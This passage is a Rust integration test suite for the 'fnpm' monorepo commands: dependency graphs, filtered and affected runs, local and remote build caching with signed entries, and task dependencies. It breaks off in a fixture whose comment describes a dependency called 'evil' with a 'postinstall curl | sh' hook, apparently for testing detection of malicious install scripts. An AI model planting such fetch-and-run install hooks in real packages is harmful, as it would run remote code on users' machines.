//! Monorepo commands end to end: `fnpm graph` and `fnpm run -r / --filter`
//! on a real npm workspace. The scripts are `node -e ...`, so no network and
//! no `fnpm setup` are needed; the tests are skipped when npm is missing.

#![allow(deprecated)]

use assert_cmd::Command;
use serde_json::{json, Value};
use std::fs;
use std::path::Path;
use tempfile::TempDir;

fn npm_available() -> bool {
    let npm = if cfg!(windows) { "npm.cmd" } else { "npm" };
    std::process::Command::new(npm)
        .arg("--version")
        .output()
        .is_ok_and(|o| o.status.success())
}

fn write_json(path: &Path, value: Value) {
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, serde_json::to_string_pretty(&value).unwrap()).unwrap();
}

/// apps/web → packages/ui. `ui build` writes dist.txt after a delay;
/// `web build` fails unless it already exists, so it proves the order.
fn monorepo(ui_build: &str) -> TempDir {
    let dir = TempDir::new().unwrap();
    let root = dir.path();
    write_json(
        &root.join("package.json"),
        json!({"name": "root", "private": true, "workspaces": ["apps/*", "packages/*"]}),
    );
    write_json(
        &root.join("packages/ui/package.json"),
        json!({"name": "@acme/ui", "version": "1.0.0", "scripts": {"build": ui_build}}),
    );
    write_json(
        &root.join("apps/web/package.json"),
        json!({
            "name": "web",
            "scripts": {
                "build": "node -e \"require('fs').readFileSync('../../packages/ui/dist.txt')\"",
                "dev": "node -e \"\""
            },
            "dependencies": {"@acme/ui": "*"}
        }),
    );
    write_json(
        &root.join("apps/docs/package.json"),
        json!({"name": "docs", "scripts": {"lint": "node -e \"\""}}),
    );
    dir
}

const SLOW_UI_BUILD: &str =
    "node -e \"setTimeout(() => require('fs').writeFileSync('dist.txt', 'ok'), 400)\"";

fn fnpm(cwd: &Path) -> Command {
    let mut cmd = Command::cargo_bin("fnpm").unwrap();
    cmd.current_dir(cwd).env("FNPM_TEST_MODE", "1");
    cmd
}

fn stdout_json(output: &std::process::Output) -> Value {
    let stdout = String::from_utf8_lossy(&output.stdout);
    serde_json::from_str(&stdout)
        .unwrap_or_else(|e| panic!("stdout is not a single JSON document ({e}):\n{stdout}"))
}

#[test]
fn graph_lists_packages_edges_and_order() {
    let dir = monorepo(SLOW_UI_BUILD);
    let output = fnpm(dir.path()).args(["graph", "--json"]).output().unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["schema"], "fnpm/v1");
    assert_eq!(report["source"], "package-json");
    assert_eq!(report["package_manager"], "npm");
    let names: Vec<&str> = report["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|p| p["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, vec!["@acme/ui", "docs", "web"]);
    assert_eq!(report["packages"][0]["dependents"], json!(["web"]));
    assert_eq!(report["packages"][2]["dependencies"], json!(["@acme/ui"]));
    assert_eq!(report["packages"][2]["path"], "apps/web");
    assert_eq!(report["order"], json!(["@acme/ui", "docs", "web"]));
}

#[test]
fn graph_works_from_a_member_directory_with_a_filter() {
    let dir = monorepo(SLOW_UI_BUILD);
    let output = fnpm(&dir.path().join("apps/web"))
        .args(["graph", "--json", "--filter", "...@acme/ui"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["order"], json!(["@acme/ui", "web"]));
}

#[test]
fn run_recursive_builds_dependencies_first() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let dir = monorepo(SLOW_UI_BUILD);
    let output = fnpm(dir.path())
        .args(["run", "build", "-r", "--json", "--concurrency", "4"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["ok"], true);
    assert_eq!(report["script"], "build");
    assert_eq!(report["missing_script"], json!(["docs"]));
    let tasks = report["tasks"].as_array().unwrap();
    assert_eq!(tasks.len(), 2);
    assert_eq!(tasks[0]["package"], "@acme/ui");
    assert_eq!(tasks[1]["package"], "web");
    assert_eq!(tasks[1]["depends_on"], json!(["@acme/ui"]));
    assert!(tasks.iter().all(|t| t["status"] == "success"), "{tasks:?}");
    assert_eq!(report["summary"]["success"], 2);
}

#[test]
fn run_failure_skips_dependents_and_exits_1() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let dir = monorepo("node -e \"process.exit(3)\"");
    let output = fnpm(dir.path())
        .args(["run", "build", "--all", "--json"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["ok"], false);
    assert_eq!(report["tasks"][0]["status"], "failed");
    assert_eq!(report["tasks"][0]["exit_code"], 3);
    assert_eq!(report["tasks"][1]["status"], "skipped");
    assert!(
        String::from_utf8_lossy(&output.stderr).contains("build failed in 1 package(s): @acme/ui")
    );
}

#[test]
fn dry_run_prints_the_plan_without_running() {
    let dir = monorepo(SLOW_UI_BUILD);
    let output = fnpm(dir.path())
        .args(["run", "build", "--filter", "web...", "--dry-run", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["dry_run"], true);
    let statuses: Vec<&str> = report["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["status"].as_str().unwrap())
        .collect();
    assert_eq!(statuses, vec!["planned", "planned"]);
    assert!(!dir.path().join("packages/ui/dist.txt").exists());
}

#[test]
fn filter_runs_only_the_selected_packages() {
    let dir = monorepo(SLOW_UI_BUILD);
    let output = fnpm(dir.path())
        .args([
            "run",
            "build",
            "--filter",
            "./apps/*",
            "--dry-run",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["tasks"].as_array().unwrap().len(), 1);
    assert_eq!(report["tasks"][0]["package"], "web");
    assert_eq!(report["tasks"][0]["depends_on"], json!([]));
}

#[test]
fn listing_scripts_per_package() {
    let dir = monorepo(SLOW_UI_BUILD);
    let output = fnpm(dir.path())
        .args(["run", "-r", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["scripts"]["web"], json!(["build", "dev"]));
    assert_eq!(report["scripts"]["docs"], json!(["lint"]));
}

#[test]
fn a_script_nobody_has_is_an_error() {
    let dir = monorepo(SLOW_UI_BUILD);
    fnpm(dir.path())
        .args(["run", "deploy", "-r"])
        .assert()
        .failure()
        .stderr(predicates::str::contains("has a \"deploy\" script"));
}

#[test]
fn workspace_flags_outside_a_monorepo_are_an_error() {
    let dir = TempDir::new().unwrap();
    write_json(&dir.path().join("package.json"), json!({"name": "solo"}));
    fnpm(dir.path())
        .args(["run", "build", "-r"])
        .assert()
        .failure()
        .stderr(predicates::str::contains("not inside a monorepo"));
    fnpm(dir.path())
        .args(["run", "build", "--dry-run"])
        .assert()
        .failure()
        .stderr(predicates::str::contains(
            "need --recursive, --filter, --affected or --with-deps",
        ));
}

fn git(dir: &Path, args: &[&str]) {
    let out = std::process::Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .output()
        .expect("git");
    assert!(out.status.success(), "git {args:?}: {out:?}");
}

/// The monorepo committed on `main`, then on a `feature` branch.
fn git_monorepo() -> Option<TempDir> {
    git_monorepo_with(SLOW_UI_BUILD)
}

fn git_monorepo_with(ui_build: &str) -> Option<TempDir> {
    if std::process::Command::new("git")
        .arg("--version")
        .output()
        .is_err()
    {
        eprintln!("git not found, skipping");
        return None;
    }
    let dir = monorepo(ui_build);
    let root = dir.path();
    fs::write(root.join(".gitignore"), "dist.txt\nruns.log\n").unwrap();
    git(root, &["init", "-q", "-b", "main"]);
    git(root, &["config", "user.email", "test@example.com"]);
    git(root, &["config", "user.name", "test"]);
    git(root, &["config", "commit.gpgsign", "false"]);
    git(root, &["add", "-A"]);
    git(root, &["commit", "-q", "-m", "init"]);
    git(root, &["checkout", "-q", "-b", "feature"]);
    Some(dir)
}

fn planned(report: &Value) -> Vec<String> {
    report["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["package"].as_str().unwrap().to_string())
        .collect()
}

#[test]
fn affected_runs_changed_packages_and_their_dependents() {
    let Some(dir) = git_monorepo() else { return };
    fs::write(dir.path().join("packages/ui/index.js"), "export {}\n").unwrap();
    let output = fnpm(dir.path())
        .env_remove("GITHUB_BASE_REF")
        .args(["run", "build", "--affected", "--dry-run", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(planned(&report), vec!["@acme/ui", "web"]);
    let changes = &report["changes"][0];
    assert_eq!(changes["base"], "main");
    assert_eq!(changes["head"], Value::Null);
    assert_eq!(changes["changed_packages"], json!(["@acme/ui"]));
    assert_eq!(changes["changed_files"], json!(["packages/ui/index.js"]));
}

#[test]
fn affected_with_nothing_changed_is_a_successful_no_op() {
    let Some(dir) = git_monorepo() else { return };
    let output = fnpm(dir.path())
        .args(["run", "build", "--affected", "--base", "main", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["ok"], true);
    assert_eq!(report["tasks"], json!([]));
}

#[test]
fn affected_combines_with_filters_and_head() {
    let Some(dir) = git_monorepo() else { return };
    fs::write(dir.path().join("apps/web/main.js"), "\n").unwrap();
    git(dir.path(), &["add", "-A"]);
    git(dir.path(), &["commit", "-q", "-m", "web"]);
    // Uncommitted: ignored with --head HEAD.
    fs::write(dir.path().join("apps/docs/wip.md"), "\n").unwrap();

    let output = fnpm(dir.path())
        .args([
            "graph",
            "--affected",
            "--base",
            "main",
            "--head",
            "HEAD",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["order"], json!(["web"]));

    // `--filter` narrows the affected set.
    let output = fnpm(dir.path())
        .args([
            "graph",
            "--affected",
            "--base",
            "main",
            "--filter",
            "docs",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    assert_eq!(stdout_json(&output)["order"], json!(["docs"]));
}

#[test]
fn ref_selector_with_dependencies_builds_what_ci_needs() {
    let Some(dir) = git_monorepo() else { return };
    fs::write(dir.path().join("apps/web/main.js"), "\n").unwrap();
    let output = fnpm(dir.path())
        .args([
            "run",
            "build",
            "--filter",
            "[main]...",
            "--dry-run",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    assert_eq!(planned(&stdout_json(&output)), vec!["@acme/ui", "web"]);
}

#[test]
fn a_root_lockfile_change_affects_everything() {
    let Some(dir) = git_monorepo() else { return };
    fs::write(dir.path().join("package-lock.json"), "{}\n").unwrap();
    let output = fnpm(dir.path())
        .args(["graph", "--affected", "--base", "main", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["order"], json!(["@acme/ui", "docs", "web"]));
    assert_eq!(
        report["changes"][0]["global_changes"],
        json!(["package-lock.json"])
    );
}

#[test]
fn affected_errors_are_clear() {
    let Some(dir) = git_monorepo() else { return };
    fnpm(dir.path())
        .args(["graph", "--affected", "--base", "nope"])
        .assert()
        .failure()
        .stderr(predicates::str::contains("unknown git ref \"nope\""));
    fnpm(dir.path())
        .args(["graph", "--base", "main"])
        .assert()
        .failure()
        .stderr(predicates::str::contains("--affected"));
}

#[test]
fn a_lockfile_change_affects_only_the_packages_it_resolves_for() {
    let Some(dir) = git_monorepo() else { return };
    let lock = |loose_envify: &str| {
        json!({
            "name": "root",
            "lockfileVersion": 3,
            "requires": true,
            "packages": {
                "": {"name": "root", "workspaces": ["apps/*", "packages/*"]},
                "apps/web": {"name": "web", "dependencies": {"@acme/ui": "*"}},
                "apps/docs": {"name": "docs"},
                "packages/ui": {"name": "@acme/ui", "version": "1.0.0", "dependencies": {"react": "^18"}},
                "node_modules/@acme/ui": {"resolved": "packages/ui", "link": true},
                "node_modules/react": {"version": "18.2.0", "dependencies": {"loose-envify": "^1.1.0"}},
                "node_modules/loose-envify": {"version": loose_envify}
            }
        })
    };
    write_json(&dir.path().join("package-lock.json"), lock("1.4.0"));
    git(dir.path(), &["add", "-A"]);
    git(dir.path(), &["commit", "-q", "-m", "lockfile"]);
    git(dir.path(), &["branch", "-f", "main"]);

    // Only a transitive dependency of ui moves.
    write_json(&dir.path().join("package-lock.json"), lock("1.4.1"));
    let output = fnpm(dir.path())
        .args(["graph", "--affected", "--base", "main", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    // ui through the lockfile, web because it depends on ui; docs untouched.
    assert_eq!(report["order"], json!(["@acme/ui", "web"]));
    let changes = &report["changes"][0];
    assert_eq!(changes["global_changes"], json!([]));
    assert_eq!(changes["changed_packages"], json!([]));
    assert_eq!(
        changes["lockfiles"],
        json!([{"file": "package-lock.json", "packages": ["@acme/ui"]}])
    );
}

/// `ui build` records each real run in runs.log, then writes dist.txt.
const COUNTED_UI_BUILD: &str = "node -e \"require('fs').appendFileSync('../../runs.log', 'ui '); require('fs').writeFileSync('dist.txt', 'ok')\"";

fn cached_build(dir: &Path, cache: &Path) -> Value {
    let output = fnpm(dir)
        .env("FNPM_CACHE_DIR", cache)
        .args(["run", "build", "-r", "--cache", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    stdout_json(&output)
}

fn cache_statuses(report: &Value) -> Vec<String> {
    report["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| {
            format!(
                "{}:{}",
                t["package"].as_str().unwrap(),
                t["cache"].as_str().unwrap()
            )
        })
        .collect()
}

#[test]
fn cache_restores_unchanged_tasks_and_reruns_changed_ones() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let Some(dir) = git_monorepo_with(COUNTED_UI_BUILD) else {
        return;
    };
    let cache = TempDir::new().unwrap();
    let runs = || fs::read_to_string(dir.path().join("runs.log")).unwrap_or_default();

    let first = cached_build(dir.path(), cache.path());
    assert_eq!(cache_statuses(&first), vec!["@acme/ui:miss", "web:miss"]);
    assert_eq!(runs(), "ui ");

    // Outputs are restored from the cache, and the script does not run.
    fs::remove_file(dir.path().join("packages/ui/dist.txt")).unwrap();
    let second = cached_build(dir.path(), cache.path());
    assert_eq!(cache_statuses(&second), vec!["@acme/ui:hit", "web:hit"]);
    assert_eq!(second["summary"]["cached"], 2);
    assert_eq!(runs(), "ui ");
    assert_eq!(
        fs::read_to_string(dir.path().join("packages/ui/dist.txt")).unwrap(),
        "ok"
    );

    // A change in ui invalidates ui and web (which depends on it).
    fs::write(dir.path().join("packages/ui/index.js"), "export {}\n").unwrap();
    let third = cached_build(dir.path(), cache.path());
    assert_eq!(cache_statuses(&third), vec!["@acme/ui:miss", "web:miss"]);
    assert_eq!(runs(), "ui ui ");

    // A change in web only invalidates web.
    fs::write(dir.path().join("apps/web/main.js"), "\n").unwrap();
    let fourth = cached_build(dir.path(), cache.path());
    assert_eq!(cache_statuses(&fourth), vec!["@acme/ui:hit", "web:miss"]);
    assert_eq!(runs(), "ui ui ");

    // --dry-run predicts the hits.
    let output = fnpm(dir.path())
        .env("FNPM_CACHE_DIR", cache.path())
        .args(["run", "build", "-r", "--cache", "--dry-run", "--json"])
        .output()
        .unwrap();
    assert_eq!(
        cache_statuses(&stdout_json(&output)),
        vec!["@acme/ui:hit", "web:hit"]
    );
}

#[test]
fn failed_tasks_are_not_cached() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let Some(dir) = git_monorepo_with("node -e \"process.exit(1)\"") else {
        return;
    };
    let cache = TempDir::new().unwrap();
    for _ in 0..2 {
        let output = fnpm(dir.path())
            .env("FNPM_CACHE_DIR", cache.path())
            .args(["run", "build", "-r", "--cache", "--json"])
            .output()
            .unwrap();
        assert_eq!(output.status.code(), Some(1));
        assert_eq!(stdout_json(&output)["tasks"][0]["cache"], "miss");
    }
}

#[test]
fn cache_outside_git_warns_and_runs() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let dir = monorepo(COUNTED_UI_BUILD);
    let cache = TempDir::new().unwrap();
    let output = fnpm(dir.path())
        .env("FNPM_CACHE_DIR", cache.path())
        .env("GIT_CEILING_DIRECTORIES", dir.path().parent().unwrap())
        .args(["run", "build", "-r", "--cache", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["tasks"][0]["cache"], Value::Null);
    assert!(report["warnings"][0]
        .as_str()
        .unwrap()
        .contains("running without the cache"));
}

/// Artifacts stored by the test server, by hash.
type Artifacts = std::sync::Arc<std::sync::Mutex<std::collections::HashMap<String, Vec<u8>>>>;

/// A minimal Turborepo-API remote cache: GET / HEAD / PUT on
/// /v8/artifacts/<hash>, bearer token required. Returns the base URL and
/// the stored artifacts.
fn remote_cache_server(token: &'static str) -> (String, Artifacts) {
    use std::io::{BufRead, BufReader, Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    let store: Artifacts = Default::default();
    let shared = std::sync::Arc::clone(&store);
    std::thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            let mut line = String::new();
            if reader.read_line(&mut line).is_err() {
                continue;
            }
            let mut parts = line.split_whitespace();
            let method = parts.next().unwrap_or("").to_string();
            let target = parts.next().unwrap_or("").to_string();
            let (mut length, mut auth) = (0usize, String::new());
            loop {
                let mut header = String::new();
                if reader.read_line(&mut header).is_err() || header.trim().is_empty() {
                    break;
                }
                let (name, value) = header.split_once(':').unwrap_or((&header, ""));
                match name.trim().to_ascii_lowercase().as_str() {
                    "content-length" => length = value.trim().parse().unwrap_or(0),
                    "authorization" => auth = value.trim().to_string(),
                    _ => {}
                }
            }
            let mut body = vec![0; length];
            let _ = reader.read_exact(&mut body);
            let key = target
                .split('?')
                .next()
                .unwrap_or("")
                .trim_start_matches("/v8/artifacts/")
                .to_string();
            let mut artifacts = shared.lock().unwrap();
            let (status, payload) = if auth != format!("Bearer {token}") {
                ("401 Unauthorized", Vec::new())
            } else {
                match method.as_str() {
                    "PUT" => {
                        artifacts.insert(key, body);
                        ("202 Accepted", Vec::new())
                    }
                    "GET" => match artifacts.get(&key) {
                        Some(a) => ("200 OK", a.clone()),
                        None => ("404 Not Found", Vec::new()),
                    },
                    "HEAD" => match artifacts.contains_key(&key) {
                        true => ("200 OK", Vec::new()),
                        false => ("404 Not Found", Vec::new()),
                    },
                    _ => ("405 Method Not Allowed", Vec::new()),
                }
            };
            drop(artifacts);
            let mut stream = stream;
            let _ = write!(
                stream,
                "HTTP/1.1 {status}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                payload.len()
            );
            let _ = stream.write_all(&payload);
        }
    });
    (url, store)
}

const REMOTE_VARS: [&str; 10] = [
    "FNPM_REMOTE_CACHE_URL",
    "FNPM_REMOTE_CACHE_TOKEN",
    "FNPM_REMOTE_CACHE_TEAM",
    "FNPM_REMOTE_CACHE_READ_ONLY",
    "FNPM_REMOTE_CACHE_SIGNATURE_KEY",
    "TURBO_API",
    "TURBO_TOKEN",
    "TURBO_TEAM",
    "TURBO_REMOTE_CACHE_READ_ONLY",
    "TURBO_REMOTE_CACHE_SIGNATURE_KEY",
];

/// `fnpm run build -r --cache --json` on a "machine": its own local cache
/// directory and remote settings.
fn remote_build(dir: &Path, local: &Path, env: &[(&str, &str)]) -> (Value, String) {
    let mut cmd = fnpm(dir);
    for var in REMOTE_VARS {
        cmd.env_remove(var);
    }
    cmd.env("FNPM_CACHE_DIR", local);
    for (k, v) in env {
        cmd.env(k, v);
    }
    let output = cmd
        .args(["run", "build", "-r", "--cache", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    (
        stdout_json(&output),
        String::from_utf8_lossy(&output.stderr).into_owned(),
    )
}

fn sources(report: &Value) -> Vec<String> {
    report["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| {
            format!(
                "{}:{}",
                t["cache"].as_str().unwrap_or("-"),
                t["cache_source"].as_str().unwrap_or("-")
            )
        })
        .collect()
}

#[test]
fn remote_cache_shares_tasks_between_machines() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let Some(dir) = git_monorepo_with(COUNTED_UI_BUILD) else {
        return;
    };
    let (url, store) = remote_cache_server("s3cr3t");
    let env = [
        ("FNPM_REMOTE_CACHE_URL", url.as_str()),
        ("FNPM_REMOTE_CACHE_TOKEN", "s3cr3t"),
    ];
    let runs = || fs::read_to_string(dir.path().join("runs.log")).unwrap_or_default();

    // Machine A builds and uploads.
    let a = TempDir::new().unwrap();
    let (report, _) = remote_build(dir.path(), a.path(), &env);
    assert_eq!(sources(&report), vec!["miss:-", "miss:-"]);
    assert_eq!(store.lock().unwrap().len(), 2);
    assert_eq!(runs(), "ui ");

    // Machine B: empty local cache, same inputs → restored from the remote.
    fs::remove_file(dir.path().join("packages/ui/dist.txt")).unwrap();
    let b = TempDir::new().unwrap();
    let (report, _) = remote_build(dir.path(), b.path(), &env);
    assert_eq!(sources(&report), vec!["hit:remote", "hit:remote"]);
    assert_eq!(report["summary"]["cached_remote"], 2);
    assert_eq!(runs(), "ui ", "nothing ran on machine B");
    assert_eq!(
        fs::read_to_string(dir.path().join("packages/ui/dist.txt")).unwrap(),
        "ok"
    );

    // ...and now it has them locally.
    let (report, _) = remote_build(dir.path(), b.path(), &env);
    assert_eq!(sources(&report), vec!["hit:local", "hit:local"]);
}

#[test]
fn signed_remote_entries_need_the_key_and_read_only_never_uploads() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let Some(dir) = git_monorepo_with(COUNTED_UI_BUILD) else {
        return;
    };
    let (url, store) = remote_cache_server("t");
    let base = [
        ("FNPM_REMOTE_CACHE_URL", url.as_str()),
        ("FNPM_REMOTE_CACHE_TOKEN", "t"),
    ];
    let signed = [
        base[0],
        base[1],
        ("FNPM_REMOTE_CACHE_SIGNATURE_KEY", "team-key"),
    ];

    // Read-only: builds, uploads nothing.
    let ro = TempDir::new().unwrap();
    let mut read_only = base.to_vec();
    read_only.push(("FNPM_REMOTE_CACHE_READ_ONLY", "1"));
    remote_build(dir.path(), ro.path(), &read_only);
    assert!(store.lock().unwrap().is_empty());

    // Signed upload.
    let a = TempDir::new().unwrap();
    remote_build(dir.path(), a.path(), &signed);
    assert_eq!(store.lock().unwrap().len(), 2);

    // Without the key, or with another one, the entries are refused and the
    // tasks run. (Read-only: otherwise they would upload their own unsigned
    // or wrongly signed artifacts, which keyed clients then refuse too.)
    for env in [read_only.clone(), {
        let mut e = read_only.clone();
        e.push(("FNPM_REMOTE_CACHE_SIGNATURE_KEY", "wrong"));
        e
    }] {
        let fresh = TempDir::new().unwrap();
        let (report, stderr) = remote_build(dir.path(), fresh.path(), &env);
        assert_eq!(sources(&report), vec!["miss:-", "miss:-"], "{stderr}");
        assert!(stderr.contains("remote cache entry rejected"), "{stderr}");
    }

    // With the key: a remote hit.
    let b = TempDir::new().unwrap();
    let (report, _) = remote_build(dir.path(), b.path(), &signed);
    assert_eq!(sources(&report), vec!["hit:remote", "hit:remote"]);

    // A writer without the key replaces the entries with unsigned ones (a
    // compromised or misconfigured client): keyed clients refuse them.
    let rogue = TempDir::new().unwrap();
    let (report, _) = remote_build(dir.path(), rogue.path(), &base);
    assert_eq!(sources(&report), vec!["miss:-", "miss:-"]);
    let c = TempDir::new().unwrap();
    let (report, stderr) = remote_build(dir.path(), c.path(), &signed);
    assert_eq!(sources(&report), vec!["miss:-", "miss:-"]);
    assert!(stderr.contains("not signed"), "{stderr}");
}

#[test]
fn an_unreachable_remote_cache_does_not_fail_the_run() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let Some(dir) = git_monorepo_with(COUNTED_UI_BUILD) else {
        return;
    };
    let local = TempDir::new().unwrap();
    let (report, stderr) = remote_build(
        dir.path(),
        local.path(),
        &[("FNPM_REMOTE_CACHE_URL", "http://127.0.0.1:9")],
    );
    assert_eq!(report["ok"], true);
    assert!(stderr.contains("disabled for this run"), "{stderr}");
    assert_eq!(
        stderr.matches("disabled for this run").count(),
        1,
        "warned once"
    );
}

/// `web test` reads ui's build output, so it only passes once ui was built.
fn add_web_test(root: &Path) {
    write_json(
        &root.join("apps/web/package.json"),
        json!({
            "name": "web",
            "scripts": {
                "build": "node -e \"\"",
                "test": "node -e \"require('fs').readFileSync('../../packages/ui/dist.txt')\""
            },
            "dependencies": {"@acme/ui": "*"}
        }),
    );
}

fn labels(report: &Value) -> Vec<(String, Vec<String>)> {
    report["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| {
            let label = format!(
                "{}:{}",
                t["package"].as_str().unwrap(),
                t["script"].as_str().unwrap()
            );
            let deps = t["depends_on"]
                .as_array()
                .unwrap()
                .iter()
                .map(|d| d.as_str().unwrap().to_string())
                .collect();
            (label, deps)
        })
        .collect()
}

#[test]
fn with_deps_builds_what_the_task_depends_on_first() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let dir = monorepo(SLOW_UI_BUILD);
    add_web_test(dir.path());

    // Alone, web's test fails: nothing built ui.
    let output = fnpm(dir.path())
        .args(["run", "test", "--filter", "web", "--json"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(1), "{output:?}");

    let output = fnpm(dir.path())
        .args([
            "run",
            "test",
            "--filter",
            "web",
            "--with-deps",
            "build",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(
        labels(&report),
        vec![
            ("@acme/ui:build".to_string(), vec![]),
            ("web:test".to_string(), vec!["@acme/ui:build".to_string()]),
        ]
    );
    assert_eq!(report["task_dependencies"], json!(["--with-deps"]));
    assert_eq!(report["summary"]["success"], 2);
}

#[test]
fn with_deps_alone_runs_in_the_current_package() {
    let dir = monorepo(SLOW_UI_BUILD);
    add_web_test(dir.path());
    let output = fnpm(&dir.path().join("apps/web"))
        .args(["run", "test", "--with-deps", "build", "--dry-run", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    let tasks: Vec<String> = labels(&report).into_iter().map(|(l, _)| l).collect();
    assert_eq!(tasks, vec!["@acme/ui:build", "web:test"]);
    assert!(report["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .all(|t| t["status"] == "planned"));
    assert!(!dir.path().join("packages/ui/dist.txt").exists());
}

#[test]
fn turbo_and_nx_depends_on_are_read_and_only_ignores_them() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    for (file, config) in [
        (
            "turbo.json",
            "{\n  // comments are fine\n  \"tasks\": { \"test\": { \"dependsOn\": [\"^build\"] }, },\n}",
        ),
        (
            "nx.json",
            r#"{"targetDefaults": {"test": {"dependsOn": [{"target": "build", "dependencies": true}]}}}"#,
        ),
    ] {
        let dir = monorepo(SLOW_UI_BUILD);
        add_web_test(dir.path());
        fs::write(dir.path().join(file), config).unwrap();

        let plan = fnpm(dir.path())
            .args(["run", "test", "--filter", "web", "--only", "--dry-run", "--json"])
            .output()
            .unwrap();
        let plan = stdout_json(&plan);
        assert_eq!(planned(&plan), vec!["web"], "{file}: --only");
        assert!(plan.get("task_dependencies").is_none(), "{file}");

        let output = fnpm(dir.path())
            .args(["run", "test", "--filter", "web", "--json"])
            .output()
            .unwrap();
        assert!(output.status.success(), "{file}: {output:?}");
        let report = stdout_json(&output);
        assert_eq!(report["task_dependencies"], json!([file]), "{file}");
        assert_eq!(
            labels(&report)[0].0,
            "@acme/ui:build",
            "{file}: ui built first"
        );
        // Read, never written.
        assert_eq!(fs::read_to_string(dir.path().join(file)).unwrap(), config);
    }
}

#[test]
fn with_deps_tasks_are_cached_per_script() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let Some(dir) = git_monorepo() else { return };
    add_web_test(dir.path());
    let cache = TempDir::new().unwrap();
    let run = || {
        let output = fnpm(dir.path())
            .args([
                "run",
                "test",
                "--filter",
                "web",
                "--with-deps",
                "build",
                "--cache",
                "--json",
            ])
            .env("FNPM_CACHE_DIR", cache.path())
            .output()
            .unwrap();
        assert!(output.status.success(), "{output:?}");
        stdout_json(&output)
    };
    assert_eq!(cache_statuses(&run()), vec!["@acme/ui:miss", "web:miss"]);
    fs::remove_file(dir.path().join("packages/ui/dist.txt")).unwrap();
    let second = run();
    assert_eq!(cache_statuses(&second), vec!["@acme/ui:hit", "web:hit"]);
    // The build's output came back from the cache.
    assert!(dir.path().join("packages/ui/dist.txt").exists());
    let keys: Vec<&str> = second["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["cache_key"].as_str().unwrap())
        .collect();
    assert_ne!(keys[0], keys[1]);
}

#[test]
fn with_deps_and_parallel_conflict() {
    let dir = monorepo(SLOW_UI_BUILD);
    fnpm(dir.path())
        .args(["run", "test", "-r", "--with-deps", "build", "--parallel"])
        .assert()
        .failure()
        .stderr(predicates::str::contains("cannot be used with"));
}

/// A workspace with dependencies laid out as npm installs them (no network):
/// web uses left@1 (hoisted, with dep) and evil (postinstall curl | sh);
/// api keeps its own left@2; the root has a tool; ui is a workspace package.
fn installed_monorepo() -> TempDir {
    let dir = TempDir::new().unwrap();
    let root = dir.path();
    write_json(
        &root.join("package.json"),
        json!({"name": "root", "private": true, "workspaces": ["apps/*", "packages/*"],
               "devDependencies": {"tool": "1"}}),
    );
    write_json(
        &root.join("apps/web/package.json"),
        json!({"name": "web", "dependencies": {"left": "^1", "evil": "1", "@acme/ui": "*"}}),
    );
    write_json(
        &root.join("apps/api/package.json"),
